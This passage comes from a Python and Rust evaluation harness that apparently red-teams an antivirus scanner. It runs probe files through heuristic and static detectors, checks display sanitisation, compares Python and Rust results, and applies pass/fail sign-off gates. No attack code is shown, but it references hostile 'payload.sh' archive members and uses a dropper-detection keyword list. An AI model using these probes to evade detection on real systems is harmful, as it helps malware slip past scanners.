                "reason": r_txt, "sha": probe["sha256"], "rule_id": None, "approved": None,
            }
            ent, _, _ = audit_records_mod.entry(row, ({}, {}))
            rec_red = audit_records_mod.record(row, details=False)
            rec_det = audit_records_mod.record(row, details=True)
            lines = investigation_mod._finding_lines(ent, audit_records_mod.advice(ent), False)
            audit_strings.extend([
                json.dumps(ent, ensure_ascii=False),
                json.dumps(rec_red, ensure_ascii=False),
                json.dumps(rec_det, ensure_ascii=False),
                "\n".join(lines),
            ])
            subj = str(rec_det.get("local_details", {}).get("subject", ""))
            local_details_subjects.append(subj)

        all_text = "\n".join(display_strings + audit_strings)

        # 1. Raw ANSI / 8-bit C1 bytes & DCS escape body
        if _RAW_ANSI_C1_RE.search(all_text):
            found_ctrl = sorted({f"0x{ord(c):02X}" for c in _RAW_ANSI_C1_RE.findall(all_text)})
            reasons.append(f"raw_ansi_or_c1_bytes_leaked:{found_ctrl}")
        for bad in probe.get("forbidden_substrings", []):
            if bad in all_text:
                reasons.append(f"leaked_ansi_escape_body:{bad}")

        # 2. Raw invisible / Unicode Tag / Word Joiner / BiDi
        if _RAW_BIDI_AND_INVIS_RE.search(all_text):
            found_u = sorted({f"U+{ord(c):04X}" for c in _RAW_BIDI_AND_INVIS_RE.findall(all_text)})
            reasons.append(f"raw_bidi_or_invisible_leaked:{found_u}")

        # 3. Unescaped XML hex entity & bare ampersand for Pango
        for ds in display_strings:
            if _RAW_XML_ENTITY_TAG_RE.search(ds):
                reasons.append(f"unescaped_xml_hex_entity:{ds[:140]!r}")
                break
            if _BARE_UNESCAPED_AMP_RE.search(ds):
                reasons.append(f"unescaped_bare_ampersand:{ds[:140]!r}")
                break

        # 4. Raw Pango tags in signals, explanation, AND audit_records.record(details=True)
        if _RAW_PANGO_RE.search("\n".join(display_strings)):
            reasons.append("raw_pango_in_hp_display")
        if _RAW_PANGO_RE.search("\n".join(audit_strings)):
            reasons.append("raw_pango_in_audit_records_details")

        # 5. Strict idempotence of sanitize_display_text
        idem_samples = [
            probe["hostile_member"],
            probe["filename"],
            expl_summary,
            *sig_details[:3],
        ]
        idem_failures: list[str] = []
        for s in idem_samples:
            once = explain_mod.sanitize_display_text(s)
            twice = explain_mod.sanitize_display_text(once)
            if once != twice:
                idem_failures.append(f"once={once!r} != twice={twice!r}")
        if idem_failures:
            reasons.append(f"sanitize_not_idempotent:{idem_failures[:2]}")

        # 6. Non-truncated provenance ending in payload.sh
        has_payload_end = any(
            entry.startswith("member:") and entry.endswith("payload.sh")
            for entry in expl_prov
        )
        if not has_payload_end:
            reasons.append(f"provenance_truncated_not_ending_in_payload_sh:{expl_prov!r}")

        extra_evidence = {
            "provenance": expl_prov,
            "local_details_subjects": local_details_subjects[:2],
            "idempotence_verified": len(idem_failures) == 0,
            "sanitized_member_preview": explain_mod.sanitize_display_text(probe["hostile_member"]),
        }

    elif probe.get("d_check") == "gen30_stress_and_coverage_zip":
        exp_rule = probe["expected_cov_rule"]
        if hp_res.get("detected") or review_hits:
            reasons.append(f"unexpected_threat_fp:hp={sig_codes},static={rev_rule_ids}")
        if not hp_res.get("limits"):
            reasons.append("hp_incomplete_false_missing_limits")
        if not limit_hits:
            reasons.append("static_no_coverage_limit")
        else:
            if exp_rule not in lim_rule_ids:
                reasons.append(f"expected_{exp_rule}_got:{lim_rule_ids}(hp_limits={hp_res.get('limits')})")
            if "coverage.probe" in lim_rule_ids:
                reasons.append(f"collapsed_to_opaque_coverage_probe:{lim_rule_ids}")
        extra_evidence = {
            "hp_limits": list(hp_res.get("limits") or ()),
            "static_limit_rules": lim_rule_ids,
            "static_limit_reasons": limit_hits,
        }

    return reasons, extra_evidence


def run_python_eval(out_path: Path, corpus_json: Path = DEFAULT_CORPUS_JSON) -> dict[str, Any]:
    _setup_hearthav_paths()
    import alert_rules
    import audit_records
    import hearthprobe
    import hearthprobe_explain
    import investigation
    import scanner

    probes = build_final_signoff_probes()
    disjoint = verify_disjointness_and_hygiene(probes, corpus_json)

    results: list[dict[str, Any]] = []
    hp_times: list[float] = []
    static_times: list[float] = []
    crashes = 0
    hangs = 0

    with tempfile.TemporaryDirectory(prefix="hearthav-h11-py-") as td:
        tmp_root = Path(td)
        for p in probes:
            pid = p["id"]
            raw = p["bytes"]
            fname = p["filename"]
            mode = p["mode"]

            # 1. Direct HearthProbe-Py scan_bytes
            t0 = time.perf_counter()
            hp_err: str | None = None
            hp_res: dict[str, Any] = {}
            try:
                hp_res = hearthprobe.scan_bytes(Path(fname), raw)
            except Exception as exc:
                hp_err = f"{type(exc).__name__}: {exc}"
                crashes += 1
            hp_ms = round((time.perf_counter() - t0) * 1000.0, 3)
            hp_times.append(hp_ms)

            # 2. Desktop custom static pipeline `scanner.inspect_static` (strictly NO ClamAV)
            cdir = tmp_root / pid
            cdir.mkdir(parents=True, exist_ok=True)
            fpath = cdir / _safe_temp_name(fname)
            fpath.write_bytes(raw)
            os.chmod(fpath, mode & 0o777)
            t1 = time.perf_counter()
            static_err: str | None = None
            static_findings: list[tuple[str, str]] = []
            try:
                with scanner.regular(fpath) as fd:
                    st = os.fstat(fd)
                    static_findings = list(scanner.inspect_static(fpath, fd, st))
            except Exception as exc:
                static_err = f"{type(exc).__name__}: {exc}"
                crashes += 1
            finally:
                try:
                    fpath.unlink(missing_ok=True)
                    cdir.rmdir()
                except OSError:
                    pass
            static_ms = round((time.perf_counter() - t1) * 1000.0, 3)
            static_times.append(static_ms)

            if hp_ms > FUZZ_CEILING_MS or static_ms > FUZZ_CEILING_MS:
                hangs += 1

            hp_detected = bool(hp_res.get("detected")) if not hp_err else False
            hp_tier = str(hp_res.get("tier", "T0"))
            hp_score = float(hp_res.get("score", 0.0))
            hp_signals = [str(s.get("code", "")) for s in (hp_res.get("signals") or ())]
            hp_limits = list(hp_res.get("limits") or ())
            static_reviews = [r for lvl, r in static_findings if lvl == "review"]
            static_limits = [r for lvl, r in static_findings if lvl == "limit"]
            static_errors = [r for lvl, r in static_findings if lvl == "error"]
            static_review_rules = [alert_rules.classify("review", r)[1] for r in static_reviews]
            static_limit_rules = [alert_rules.classify("limit", r)[1] for r in static_limits]
            static_detected = bool(static_reviews)

            suite = p["suite"]
            passed = True
            fail_reasons: list[str] = []
            extra_evidence: dict[str, Any] = {}

            if hp_err:
                passed = False
                fail_reasons.append(f"hp_exception:{hp_err}")
            if static_err:
                passed = False
                fail_reasons.append(f"static_exception:{static_err}")
            if static_errors:
                passed = False
                fail_reasons.append(f"static_error:{static_errors}")

            if suite == "A":
                if not hp_detected:
                    passed = False
                    fail_reasons.append(f"hp_evaded(tier={hp_tier},score={hp_score})")
                elif TIER_ORDER.get(hp_tier, 0) < TIER_ORDER.get(p["min_tier"], 1):
                    passed = False
                    fail_reasons.append(f"hp_tier_low({hp_tier}<{p['min_tier']})")
                if not static_detected:
                    passed = False
                    fail_reasons.append("inspect_static_evaded")
                if p.get("a_check"):
                    sp_reasons, extra_evidence = _eval_special_probe_py(
                        p, hp_res, static_findings, static_err,
                        alert_rules_mod=alert_rules,
                        audit_records_mod=audit_records,
                        investigation_mod=investigation,
                        explain_mod=hearthprobe_explain,
                    )
                    if sp_reasons:
                        passed = False
                        fail_reasons.extend(sp_reasons)
            elif suite == "B":
                if hp_detected:
                    passed = False
                    fail_reasons.append(f"hp_fp(tier={hp_tier},sigs={hp_signals})")
                if static_detected:
                    passed = False
                    fail_reasons.append(f"inspect_static_fp(rules={static_review_rules})")
                if static_limits:
                    passed = False
                    fail_reasons.append(f"spurious_limit({static_limit_rules})")
            elif suite == "C":
                sp_reasons, extra_evidence = _eval_special_probe_py(
                    p, hp_res, static_findings, static_err,
                    alert_rules_mod=alert_rules,
                    audit_records_mod=audit_records,
                    investigation_mod=investigation,
                    explain_mod=hearthprobe_explain,
                )
                if sp_reasons:
                    passed = False
                    fail_reasons.extend(sp_reasons)
            elif suite == "D":
                if hp_ms > FUZZ_CEILING_MS:
                    passed = False
                    fail_reasons.append(f"hp_latency_sla_exceeded:{hp_ms}ms>{FUZZ_CEILING_MS}ms")
                if static_ms > FUZZ_CEILING_MS:
                    passed = False
                    fail_reasons.append(f"static_latency_sla_exceeded:{static_ms}ms>{FUZZ_CEILING_MS}ms")
                sp_reasons, extra_evidence = _eval_special_probe_py(
                    p, hp_res, static_findings, static_err,
                    alert_rules_mod=alert_rules,
                    audit_records_mod=audit_records,
                    investigation_mod=investigation,
                    explain_mod=hearthprobe_explain,
                )
                if sp_reasons:
                    passed = False
                    fail_reasons.extend(sp_reasons)

            results.append({
                "id": pid,
                "suite": suite,
                "h10_target": p["h10_target"],
                "category": p["category"],
                "title": p["title"],
                "filename": fname,
                "sha256": p["sha256"],
                "byte_len": p["byte_len"],
                "min_tier": p["min_tier"],
                "target_summary": p["target_summary"],
                "expected_detected": p["expected_detected"],
                "passed_py": passed,
                "fail_reasons_py": fail_reasons,
                "extra_evidence": extra_evidence,
                "py_hp": {
                    "detected": hp_detected,
                    "tier": hp_tier,
                    "score": hp_score,
                    "signals": hp_signals,
                    "limits": hp_limits,
                    "incomplete": bool(hp_limits),
                    "elapsed_ms": hp_ms,
                    "error": hp_err,
                    "explanation_summary": str((hp_res.get("explanation") or {}).get("summary", ""))[:240],
                    "explanation_provenance": list((hp_res.get("explanation") or {}).get("provenance") or ()),
                },
                "py_static": {
                    "detected": static_detected,
                    "review_rules": static_review_rules,
                    "limit_rules": static_limit_rules,
                    "errors": static_errors,
                    "elapsed_ms": static_ms,
                    "error": static_err,
                },
            })

    doc = {
        "schema": "hearthav.scanner.v5.redteam_final_py.v1",
        "environment": {
            "platform": platform.platform(),
            "kernel": platform.release(),
            "python": platform.python_version(),
        },
        "disjointness_proof": disjoint,
        "summary_py": {
            "total_probes": len(results),
            "crashes": crashes,
            "hangs_over_250ms": hangs,
            "hp_p50_ms": _percentile(hp_times, 50),
            "hp_p99_ms": _percentile(hp_times, 99),
            "hp_max_ms": round(max(hp_times), 3) if hp_times else 0.0,
            "static_p50_ms": _percentile(static_times, 50),
            "static_p99_ms": _percentile(static_times, 99),
            "static_max_ms": round(max(static_times), 3) if static_times else 0.0,
        },
        "results": results,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(doc, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return doc


# ---------------------------------------------------------------------------
# Offline Docker Rust `hearth-probe` Detailed Evaluator (ALL 10 Probes!)
# ---------------------------------------------------------------------------
_RUST_DETAILED_EVAL_MAIN = r'''
use std::fs;
use std::io::{self, BufRead, BufReader, Write};
use std::panic::{catch_unwind, AssertUnwindSafe};
use std::time::Instant;

use hearth_probe::ProbeEngine;

fn esc_json(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn main() {
    let manifest_path = std::env::args().nth(1).expect("manifest path");
    let engine = ProbeEngine::new();
    let f = fs::File::open(&manifest_path).expect("open manifest");
    let mut stdout = io::BufWriter::new(io::stdout());
    for line in BufReader::new(f).lines() {
        let line = line.expect("read line");
        if line.trim().is_empty() {
            continue;
        }
        let mut parts = line.splitn(3, '\t');
        let pid = parts.next().unwrap_or("");
        let path = parts.next().unwrap_or("");
        let hint = parts.next().unwrap_or("");
        let data = match fs::read(path) {
            Ok(b) => b,
            Err(e) => {
                writeln!(
                    stdout,
                    "{{\"id\":{},\"error\":{}}}",
                    esc_json(pid),
                    esc_json(&format!("io_error: {e}"))
                ).unwrap();
                continue;
            }
        };
        let t0 = Instant::now();
        let res = catch_unwind(AssertUnwindSafe(|| engine.scan_bytes_detailed(hint, &data)));
        let ms = (t0.elapsed().as_secs_f64() * 1000.0 * 1000.0).round() / 1000.0;
        match res {
            Ok(det) => {
                let v = det.verdict;
                let sigs: Vec<String> = det.signals.iter().map(|s| esc_json(&s.code)).collect();
                let gaps: Vec<String> = v.coverage_gaps.iter().map(|g| esc_json(g)).collect();
                let score = (f64::from(v.score) * 10000.0).round() / 10000.0;
                writeln!(
                    stdout,
                    "{{\"id\":{},\"detected\":{},\"tier\":{},\"score\":{},\"top_signal\":{},\"signals\":[{}],\"incomplete\":{},\"coverage_gaps\":[{}],\"elapsed_ms\":{},\"error\":null}}",
                    esc_json(pid),
                    v.detected,
                    v.tier,
                    score,
                    esc_json(&v.top_signal),
                    sigs.join(","),
                    v.incomplete,
                    gaps.join(","),
                    ms,
                ).unwrap();
            }
            Err(_) => {
                writeln!(
                    stdout,
                    "{{\"id\":{},\"detected\":false,\"tier\":0,\"score\":0.0,\"top_signal\":\"\",\"signals\":[],\"incomplete\":false,\"coverage_gaps\":[],\"elapsed_ms\":{},\"error\":\"rust_panic\"}}",
                    esc_json(pid),
                    ms,
                ).unwrap();
            }
        }
    }
    stdout.flush().unwrap();
}
'''


def run_rust_eval(
    out_path: Path,
    *,
    image: str = DEFAULT_RUST_IMAGE,
    corpus_json: Path = DEFAULT_CORPUS_JSON,
) -> dict[str, Any]:
    t0 = time.perf_counter()
    probes = build_final_signoff_probes()
    disjoint = verify_disjointness_and_hygiene(probes, corpus_json)

    core_dir = (REPO_ROOT / "HearthAV" / "core").resolve()
    cargo_home = (Path.home() / ".cargo").resolve()
    if not core_dir.is_dir():
        raise FileNotFoundError(f"Rust workspace not found: {core_dir}")
    if not cargo_home.is_dir():
        raise FileNotFoundError(f"Offline Cargo cache not found: {cargo_home}")

    with tempfile.TemporaryDirectory(prefix="hearthav-h11-rs-") as td:
        work = Path(td)
        files_dir = work / "files"
        files_dir.mkdir(parents=True, exist_ok=True)
        eval_crate = work / "eval_crate"
        (eval_crate / "src").mkdir(parents=True, exist_ok=True)
        (eval_crate / "Cargo.toml").write_text(
            '[package]\nname = "h11_eval"\nversion = "0.1.0"\nedition = "2021"\n\n'
            '[dependencies]\nhearth-probe = { path = "/work/core/crates/hearth-probe" }\n',
            encoding="utf-8",
        )
        (eval_crate / "src" / "main.rs").write_text(_RUST_DETAILED_EVAL_MAIN, encoding="utf-8")

        manifest_path = work / "manifest.tsv"
        out_jsonl = work / "rust_out.jsonl"

        manifest_lines: list[str] = []
        for p in probes:
            pid = p["id"]
            cdir = files_dir / pid
            cdir.mkdir(parents=True, exist_ok=True)
            fname = _safe_temp_name(p["filename"])
            fpath = cdir / fname
            fpath.write_bytes(p["bytes"])
            guest_path = f"/work/input/files/{pid}/{fname}"
            hint = p["filename"].replace("\t", " ").replace("\n", " ").replace("\r", " ")
            manifest_lines.append(f"{pid}\t{guest_path}\t{hint}")

        manifest_path.write_text("\n".join(manifest_lines) + "\n", encoding="utf-8")

        bash_cmd = (
            "set -euo pipefail; "
            "export CARGO_TARGET_DIR=/tmp/hearth-h11-target; "
            "export CARGO_HOME=/opt/cargo_cache; "
            "cp /work/core/Cargo.lock /work/input/eval_crate/Cargo.lock; "
            "cd /work/input/eval_crate; "
            "cargo build --release --offline >&2; "
            "/tmp/hearth-h11-target/release/h11_eval /work/input/manifest.tsv > /work/input/rust_out.jsonl"
        )
        uid_gid = f"{os.getuid()}:{os.getgid()}"
        cmd = [
            "docker", "run", "--rm",
            "--network", "none",
            "-u", uid_gid,
            "-v", f"{core_dir}:/work/core:ro",
            "-v", f"{cargo_home}:/opt/cargo_cache:ro",
            "-v", f"{work}:/work/input:rw",
            image,
            "bash", "-c", bash_cmd,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, check=False)
        if proc.returncode != 0:
            raise RuntimeError(
                f"Offline Rust h11_eval failed (rc={proc.returncode}):\n"
                f"STDERR:\n{proc.stderr[-3000:]}\nSTDOUT:\n{proc.stdout[-1000:]}"
            )

        results_by_id: dict[str, dict[str, Any]] = {}
        rust_panics = 0
        for line in out_jsonl.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line:
                continue
            row = json.loads(line)
            pid = row.get("id")
            if not pid:
                continue
            if row.get("error"):
                rust_panics += 1
            results_by_id[pid] = {
                "detected": bool(row.get("detected")),
                "tier": f"T{int(row.get('tier', 0))}",
                "score": float(row.get("score", 0.0)),
                "top_signal": str(row.get("top_signal", "")),
                "signals": list(row.get("signals") or ()),
                "incomplete": bool(row.get("incomplete")),
                "coverage_gaps": list(row.get("coverage_gaps") or ()),
                "elapsed_ms": round(float(row.get("elapsed_ms", 0.0)), 3),
                "error": row.get("error"),
            }

    doc = {
        "schema": "hearthav.scanner.v5.redteam_final_rust.v1",
        "image": image,
        "uid_gid": f"{os.getuid()}:{os.getgid()}",
        "network": "none",
        "disjointness_verified": disjoint["disjointness_verified"],
        "probes_expected": len(probes),
        "probes_evaluated": len(results_by_id),
        "rust_panics": rust_panics,
        "elapsed_s": round(time.perf_counter() - t0, 3),
        "results_by_id": results_by_id,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(doc, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return doc


# ---------------------------------------------------------------------------
# Baseline Verification Helpers (H7 90/90, H9 20/20, S3_C5 481/481)
# ---------------------------------------------------------------------------
def _verify_h7_post_h10(path: Path) -> dict[str, Any]:
    if not path.is_file():
        return {"present": False, "all_100_pct": False}
    doc = json.loads(path.read_text(encoding="utf-8"))
    m = doc.get("metrics", {})
    ok = (
        doc.get("verdict") == "ACCEPT"
        and m.get("suite_a_evasions", {}).get("recall_unified_pct") == 100.0
        and m.get("suite_a_evasions", {}).get("recall_rust_hp_pct") == 100.0
        and m.get("suite_b_benign_twins", {}).get("fpr_unified_pct") == 0.0
        and m.get("suite_b_benign_twins", {}).get("fpr_rust_hp_pct") == 0.0
        and m.get("suite_c_context_sanitization", {}).get("score_pct") == 100.0
        and m.get("suite_d_fuzz_latency", {}).get("score_pct") == 100.0
        and m.get("suite_d_fuzz_latency", {}).get("crashes_and_panics") == 0
        and m.get("suite_e_py_rust_parity", {}).get("parity_pct") == 100.0
    )
    return {
        "present": True,
        "path": str(path.relative_to(REPO_ROOT)),
        "verdict": doc.get("verdict"),
        "all_100_pct": ok,
        "suite_a_recall_pct": m.get("suite_a_evasions", {}).get("recall_unified_pct"),
        "suite_b_fpr_pct": m.get("suite_b_benign_twins", {}).get("fpr_unified_pct"),
        "suite_c_context_pct": m.get("suite_c_context_sanitization", {}).get("score_pct"),
        "suite_d_fuzz_pct": m.get("suite_d_fuzz_latency", {}).get("score_pct"),
        "suite_e_parity_pct": m.get("suite_e_py_rust_parity", {}).get("parity_pct"),
        "probes_total": m.get("suite_e_py_rust_parity", {}).get("total_compared"),
    }


def _verify_h9_post_h10(path: Path) -> dict[str, Any]:
    if not path.is_file():
        return {"present": False, "all_100_pct": False}
    doc = json.loads(path.read_text(encoding="utf-8"))
    m = doc.get("metrics", {})
    ok = (
        doc.get("verdict") == "ACCEPT"
        and m.get("suite_a_unseen_threats", {}).get("recall_unified_pct") == 100.0
        and m.get("suite_a_unseen_threats", {}).get("recall_rust_hp_pct") == 100.0
        and m.get("suite_b_unseen_benign_twins", {}).get("fpr_unified_pct") == 0.0
        and m.get("suite_b_unseen_benign_twins", {}).get("fpr_rust_hp_pct") == 0.0
        and m.get("suite_c_unseen_context_coverage", {}).get("score_pct") == 100.0
        and m.get("suite_d_unseen_stress", {}).get("score_pct") == 100.0
        and m.get("suite_d_unseen_stress", {}).get("crashes_and_panics") == 0
        and m.get("suite_e_py_rust_parity", {}).get("parity_pct") == 100.0
    )
    return {
        "present": True,
        "path": str(path.relative_to(REPO_ROOT)),
        "verdict": doc.get("verdict"),
        "all_100_pct": ok,
        "suite_a_recall_pct": m.get("suite_a_unseen_threats", {}).get("recall_unified_pct"),
        "suite_b_fpr_pct": m.get("suite_b_unseen_benign_twins", {}).get("fpr_unified_pct"),
        "suite_c_context_pct": m.get("suite_c_unseen_context_coverage", {}).get("score_pct"),
        "suite_d_stress_pct": m.get("suite_d_unseen_stress", {}).get("score_pct"),
        "suite_e_parity_pct": m.get("suite_e_py_rust_parity", {}).get("parity_pct"),
        "probes_total": m.get("suite_e_py_rust_parity", {}).get("total_compared"),
    }


def _verify_s3_c5(path: Path) -> dict[str, Any]:
    if not path.is_file():
        return {"present": False, "all_100_pct": False}
    doc = json.loads(path.read_text(encoding="utf-8"))
    s = doc.get("summary", {})
    ok = (
        s.get("overall_v5_score_pct") == 100.0
        and s.get("detection_recall_pct") == 100.0
        and s.get("benign_twin_fpr_pct") == 0.0
        and s.get("real_os_fpr_pct") == 0.0
        and s.get("pyrs_parity_pct") == 100.0
        and float(s.get("scan_p99_ms", 999.0)) <= 40.0
    )
    return {
        "present": True,
        "path": str(path.relative_to(REPO_ROOT)),
        "all_100_pct": ok,
        "overall_v5_score_pct": s.get("overall_v5_score_pct"),
        "scan_p99_ms": s.get("scan_p99_ms"),
        "pyrs_parity_pct": s.get("pyrs_parity_pct"),
    }


# ---------------------------------------------------------------------------
# Merge Python VM + Rust Docker Reports & Evaluate Final Law 5 Sign-Off Gates
# ---------------------------------------------------------------------------
def merge_reports(
    py_json: Path,
    rs_json: Path,
    out_path: Path,
    *,
    h7_post_h10_json: Path = DEFAULT_H7_POST_H10_JSON,
    h9_post_h10_json: Path = DEFAULT_H9_POST_H10_JSON,
    s3_c5_json: Path = DEFAULT_S3_C5_JSON,
) -> dict[str, Any]:
    py_doc = json.loads(py_json.read_text(encoding="utf-8"))
    rs_doc = json.loads(rs_json.read_text(encoding="utf-8"))
    rs_map: dict[str, dict[str, Any]] = rs_doc["results_by_id"]

    h7_verified = _verify_h7_post_h10(h7_post_h10_json)
    h9_verified = _verify_h9_post_h10(h9_post_h10_json)
    s3_c5_verified = _verify_s3_c5(s3_c5_json)

    merged_rows: list[dict[str, Any]] = []
    parity_diffs: list[dict[str, Any]] = []

    rs_times: list[float] = []
    rs_hangs = 0
    parity_total = 0
    parity_matches = 0
    det_parity_matches = 0

    for row in py_doc["results"]:
        pid = row["id"]
        rs = rs_map.get(pid)
        row["rust_hp"] = rs
        rs_fail_reasons: list[str] = []

        if rs is not None:
            rs_times.append(float(rs["elapsed_ms"]))
            if float(rs["elapsed_ms"]) > FUZZ_CEILING_MS:
                rs_hangs += 1
                rs_fail_reasons.append(f"rs_latency_sla_exceeded:{rs['elapsed_ms']}ms>{FUZZ_CEILING_MS}ms")
            if rs.get("error"):
                rs_fail_reasons.append(f"rs_error:{rs['error']}")

            py_det = bool(row["py_hp"]["detected"])
            rs_det = bool(rs["detected"])
            py_inc = bool(row["py_hp"]["incomplete"])
            rs_inc = bool(rs["incomplete"])
            det_match = py_det == rs_det
            inc_match = py_inc == rs_inc

            suite = row["suite"]
            if suite == "A":
                if not rs_det:
                    rs_fail_reasons.append(f"rs_evaded(tier={rs['tier']},score={rs['score']})")
                elif TIER_ORDER.get(rs["tier"], 0) < TIER_ORDER.get(row.get("min_tier", "T2"), 2):
                    rs_fail_reasons.append(f"rs_tier_low({rs['tier']}<{row.get('min_tier', 'T2')})")
                if pid == "GEN_25":
                    rs_sigs = list(rs.get("signals") or ())
                    if rs["tier"] != "T4" or float(rs["score"]) < 8.5:
                        rs_fail_reasons.append(f"rs_expected_T4_ge_8.5_got:{rs['tier']}({rs['score']})")
                    if "archive.private_stores_v2" not in rs_sigs:
                        rs_fail_reasons.append(f"rs_missing_archive.private_stores_v2:got={rs_sigs}")
                    has_rs_dropper = any(
                        any(tok in s.lower() for tok in ("obfuscated", "exec", "fetch", "dropper", "shell", "network"))
                        for s in rs_sigs
                        if s != "archive.private_stores_v2"
                    )
                    if not has_rs_dropper:
                        rs_fail_reasons.append(f"rs_short_circuited_missing_dropper:got={rs_sigs}")
            elif suite == "B":
                if rs_det:
                    rs_fail_reasons.append(f"rs_fp(tier={rs['tier']},sigs={rs['signals']})")
            elif suite == "C":
                if pid == "GEN_29" and not rs_det:
                    rs_fail_reasons.append("rs_evaded_gen29")
            elif suite == "D":
                if pid == "GEN_30":
                    if rs_det:
                        rs_fail_reasons.append(f"rs_fp_gen30:{rs['signals']}")
                    if not rs_inc:
                        rs_fail_reasons.append("rs_missing_incomplete_gen30")

            # Parity check: detected (+ T4/private_stores_v2 on GEN_25, + incomplete on GEN_30)
            if pid == "GEN_25":
                py_has_v2 = "archive.private_stores_v2" in row["py_hp"]["signals"]
                rs_has_v2 = "archive.private_stores_v2" in (rs.get("signals") or ())
                full_match = det_match and (py_has_v2 == rs_has_v2) and (row["py_hp"]["tier"] == rs["tier"])
            elif pid == "GEN_30":
                full_match = det_match and inc_match
            else:
                full_match = det_match

            parity_total += 1
            if det_match:
                det_parity_matches += 1
            if full_match:
                parity_matches += 1
            else:
                parity_diffs.append({
                    "id": pid,
                    "suite": row["suite"],
                    "h10_target": row["h10_target"],
                    "title": row["title"],
                    "py_detected": py_det,
                    "rs_detected": rs_det,
                    "py_tier": row["py_hp"]["tier"],
                    "rs_tier": rs["tier"],
                    "py_signals": row["py_hp"]["signals"],
                    "rs_signals": rs.get("signals", []),
                    "py_incomplete": py_inc,
                    "rs_incomplete": rs_inc,
                    "py_limits": row["py_hp"]["limits"],
                    "rs_gaps": rs["coverage_gaps"],
                })
            row["parity_detected_match"] = det_match
            row["parity_incomplete_match"] = inc_match
            row["parity_full_match"] = full_match
        else:
            rs_fail_reasons.append("rs_missing_result")

        row["fail_reasons_rs"] = rs_fail_reasons
        row["passed_unified"] = bool(row["passed_py"]) and len(rs_fail_reasons) == 0
        merged_rows.append(row)

    suite_a = [r for r in merged_rows if r["suite"] == "A"]
    suite_b = [r for r in merged_rows if r["suite"] == "B"]
    suite_c = [r for r in merged_rows if r["suite"] == "C"]
    suite_d = [r for r in merged_rows if r["suite"] == "D"]

    a_py_hp_hit = sum(
        1 for r in suite_a
        if r["py_hp"]["detected"]
        and TIER_ORDER.get(r["py_hp"]["tier"], 0) >= TIER_ORDER.get(r["min_tier"], 2)
    )
    a_py_static_hit = sum(1 for r in suite_a if r["py_static"]["detected"])
    a_py_pass = sum(1 for r in suite_a if r["passed_py"])
    a_rs_hit = sum(
        1 for r in suite_a
        if (r["rust_hp"] or {}).get("detected")
        and TIER_ORDER.get((r["rust_hp"] or {}).get("tier", "T0"), 0) >= TIER_ORDER.get(r["min_tier"], 2)
    )
    a_unified_pass = sum(1 for r in suite_a if r["passed_unified"])

    b_py_hp_fp = sum(1 for r in suite_b if r["py_hp"]["detected"])
    b_py_static_fp = sum(1 for r in suite_b if r["py_static"]["detected"])
    b_py_any_fp = sum(1 for r in suite_b if not r["passed_py"])
    b_rs_fp = sum(1 for r in suite_b if (r["rust_hp"] or {}).get("detected"))
    b_unified_fp = sum(1 for r in suite_b if not r["passed_unified"])

    c_py_pass = sum(1 for r in suite_c if r["passed_py"])
    c_unified_pass = sum(1 for r in suite_c if r["passed_unified"])
    d_unified_pass = sum(1 for r in suite_d if r["passed_unified"])
    all_unified_pass = sum(1 for r in merged_rows if r["passed_unified"])

    recall_unified_pct = round(100.0 * a_unified_pass / max(1, len(suite_a)), 2)
    recall_py_pct = round(100.0 * a_py_pass / max(1, len(suite_a)), 2)
    recall_py_hp_pct = round(100.0 * a_py_hp_hit / max(1, len(suite_a)), 2)
    recall_py_static_pct = round(100.0 * a_py_static_hit / max(1, len(suite_a)), 2)
    recall_rs_pct = round(100.0 * a_rs_hit / max(1, len(suite_a)), 2)

    fpr_unified_pct = round(100.0 * b_unified_fp / max(1, len(suite_b)), 2)
    fpr_py_hp_pct = round(100.0 * b_py_hp_fp / max(1, len(suite_b)), 2)
    fpr_py_static_pct = round(100.0 * b_py_static_fp / max(1, len(suite_b)), 2)
    fpr_rs_pct = round(100.0 * b_rs_fp / max(1, len(suite_b)), 2)

    context_pct = round(100.0 * c_unified_pass / max(1, len(suite_c)), 2)
    stress_cov_pct = round(100.0 * d_unified_pass / max(1, len(suite_d)), 2)
    parity_pct = round(100.0 * parity_matches / max(1, parity_total), 2)
    det_parity_pct = round(100.0 * det_parity_matches / max(1, parity_total), 2)

    total_crashes_panics = int(py_doc["summary_py"]["crashes"]) + int(rs_doc["rust_panics"])
    total_hangs = int(py_doc["summary_py"]["hangs_over_250ms"]) + rs_hangs

    # Strict Final Law 5 Sign-Off Gates
    gates = {
        "unseen_post_h10_threat_recall_eq_100": recall_unified_pct == 100.0,
        "unseen_post_h10_benign_twin_fpr_eq_0": fpr_unified_pct == 0.0,
        "unseen_post_h10_context_sanitization_eq_100": context_pct == 100.0,
        "unseen_post_h10_stress_coverage_eq_100": (
            stress_cov_pct == 100.0 and total_crashes_panics == 0 and total_hangs == 0
        ),
        "py_rust_parity_eq_100_zero_panics": (
            parity_pct == 100.0 and int(rs_doc["rust_panics"]) == 0
        ),
        "h7_post_h10_90_probe_100_pct": bool(h7_verified.get("all_100_pct")),
        "h9_post_h10_20_probe_100_pct": bool(h9_verified.get("all_100_pct")),
        "s3_c5_481_corpus_100_pct": bool(s3_c5_verified.get("all_100_pct")),
    }
    failed_gates = [k for k, ok in gates.items() if not ok]
    if not failed_gates:
        verdict = "ACCEPT"
    elif total_crashes_panics > 0 or recall_unified_pct < 80.0 or fpr_unified_pct > 0.0:
        verdict = "REJECT"
    else:
        verdict = "REVISE"

    metrics = {
        "overall": {
            "total_probes": len(merged_rows),
            "unified_passed": all_unified_pass,
            "pass_rate_pct": round(100.0 * all_unified_pass / max(1, len(merged_rows)), 2),
        },
        "suite_a_unseen_post_h10_threats": {
            "total": len(suite_a),
            "unified_passed": a_unified_pass,
            "py_both_passed": a_py_pass,
            "py_hp_detected": a_py_hp_hit,
            "py_static_detected": a_py_static_hit,
            "rust_hp_detected": a_rs_hit,
